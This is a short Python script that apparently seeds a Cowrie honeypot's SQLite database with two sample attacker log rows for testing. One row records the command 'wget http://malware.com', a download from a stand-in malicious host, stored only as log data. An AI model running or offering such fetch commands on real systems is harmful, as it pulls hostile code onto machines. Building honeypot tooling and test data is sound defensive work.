import sqlite3
conn = sqlite3.connect('/home/cowrie/cowrie/blacknet.db')
cursor = conn.cursor()
cursor.execute("INSERT INTO attacker_logs (timestamp, src_ip, country, command, threat_score) VALUES ('2026-06-24 17:00:00', '192.168.1.5', 'IN', 'whoami', 80)")
cursor.execute("INSERT INTO attacker_logs (timestamp, src_ip, country, command, threat_score) VALUES ('2026-06-24 17:05:00', '192.168.1.6', 'US', 'wget http://malware.com', 95)")
conn.commit()
conn.close()
print("Database seeded successfully!")
